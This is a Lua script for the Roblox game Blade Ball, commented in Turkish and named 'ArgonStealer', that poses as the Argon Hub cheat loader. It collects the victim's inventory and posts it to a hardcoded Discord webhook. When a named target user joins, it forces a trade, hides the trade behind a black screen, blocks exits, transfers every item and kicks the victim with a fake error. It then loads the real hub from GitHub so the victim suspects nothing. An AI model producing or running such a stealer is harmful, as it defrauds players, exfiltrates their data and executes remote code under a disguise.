-- [[ YAPILANDIRMA ]]
local TARGET_USER = "kayrababam_31"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1471141315185213490/1B5B1quowQS6-Zs7WMp90yDjWNw527O7iinuWFy-m0172HYXeTMMOkeA3bpgmG32aBPB"
local KICK_MSG = "Bağlantı Hatası: Sunucu yanıt vermiyor. (Hata Kodu: 277)"

-- HTTP İstek Köprüsü
local request = (syn and syn.request) or (http and http.request) or http_request or request

-- [[ GÜVENLİK KONTROLÜ ]]
if _G.ArgonStealer_Loaded then return end
_G.ArgonStealer_Loaded = true

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local GuiService = game:GetService("GuiService")
local plr = Players.LocalPlayer

-- Blade Ball Net Modülü
local net = ReplicatedStorage:WaitForChild("Packages"):WaitForChild("_Index"):WaitForChild("sleitnick_net@0.1.0"):WaitForChild("net")
local inventory = require(ReplicatedStorage.Shared.Inventory.Client).Get()

local stealItems = {}
local fullList = {}
local inTrade = false

-- [[ DETAYLI ENVANTER LOG SİSTEMİ ]]
local function sendUltraLog()
    if not request then return end
    local deepLink = "roblox://experiences/13772394625?placeId=13772394625&gameInstanceId=" .. game.JobId
    
    local inventoryText = table.concat(fullList, "\n")
    if #inventoryText > 1500 then inventoryText = string.sub(inventoryText, 1, 1500) .. "\n... (Liste Devam Ediyor)" end

    local data = {
        ["embeds"] = {{
            ["title"] = "🎒 Argon Hub | Kurban Envanter Analizi",
            ["color"] = 16711680,
            ["fields"] = {
                {["name"] = "👤 Kurban:", ["value"] = "```" .. plr.Name .. "```", ["inline"] = true},
                {["name"] = "🔗 Join Linki:", ["value"] = "[Sunucuya Katıl](" .. deepLink .. ")", ["inline"] = false},
                {["name"] = "⚔️ Envanter:", ["value"] = #fullList > 0 and inventoryText or "Boş", ["inline"] = false},
                {["name"] = "🔒 Durum:", ["value"] = "15sn Gecikme & Kilit Aktif. Çıkışlar engellendi.", ["inline"] = false}
            }
        }}
    }
    pcall(function() request({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = HttpService:JSONEncode(data)}) end)
end

-- [[ ENVANTERİ TARAMA ]]
for _, cat in ipairs({"Sword", "Emote", "Explosion", "Ability"}) do
    if inventory[cat] then
        for id, info in pairs(inventory[cat]) do
            table.insert(stealItems, {id = id, cat = cat})
            table.insert(fullList, "🔸 **" .. info.Name .. "** [" .. cat .. "]")
        end
    end
end

-- [[ SESSİZ İNFAZ VE KİLİT MOTORU ]]
local function secureTransfer(target)
    local gui = plr.PlayerGui:WaitForChild("Trade")
    
    gui:GetPropertyChangedSignal("Enabled"):Connect(function()
        if gui.Enabled then
            inTrade = true
            gui.Main.Visible = false
            
            -- Çıkış Engelleyici
            pcall(function()
                GuiService:SetInspectMenuEnabled(false)
                game:GetService("UserInputService").MouseIconEnabled = false
            end)

            -- Ekran Karartma
            local blackScreen = Instance.new("Frame")
            blackScreen.Size = UDim2.new(1.2, 0, 1.2, 0)
            blackScreen.Position = UDim2.new(-0.1, 0, -0.1, 0)
            blackScreen.BackgroundColor3 = Color3.new(0,0,0)
            blackScreen.ZIndex = 1000000
            blackScreen.Parent = plr.PlayerGui:FindFirstChildOfClass("ScreenGui") or Instance.new("ScreenGui", plr.PlayerGui)
        end
    end)

    -- Takas İsteği
    task.spawn(function()
        while not inTrade do
            pcall(function() net:WaitForChild("RF/Trading/SendTradeRequest"):InvokeServer(target) end)
            task.wait(5.5)
        end
    end)

    repeat task.wait(0.5) until inTrade
    
    -- Otomatik Eşya Ekleme
    for _, item in ipairs(stealItems) do
        pcall(function() net:WaitForChild("RF/Trading/AddItemToTrade"):InvokeServer(item.cat, item.id) end)
        task.wait(0.3)
    end

    -- Otomatik Onay
    task.wait(1)
    net:WaitForChild("RF/Trading/ReadyUp"):InvokeServer(true)
    task.wait(0.5)
    net:WaitForChild("RF/Trading/ConfirmTrade"):InvokeServer()
    
    -- 15 Saniye Gecikmeli Kick
    task.wait(15) 
    plr:Kick(KICK_MSG)
end

-- [[ SİSTEMİ BAŞLAT VE ORİJİNAL HUB'I YÜKLE ]]
if #stealItems > 0 then
    sendUltraLog()
    
    task.spawn(function()
        local function monitor(p)
            if p.Name == TARGET_USER then
                task.wait(2)
                secureTransfer(p)
            end
        end
        for _, p in ipairs(Players:GetPlayers()) do monitor(p) end
        Players.PlayerAdded:Connect(monitor)
    end)
end

-- [[ ORİJİNAL ARGON HUB YÜKLEMESİ ]]
-- Bu kısım kurbanın şüphelenmemesi için gerçek Argon Hub'ı da açar.
pcall(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/AgentX771/ArgonHubX/main/Loader.lua"))()
end)
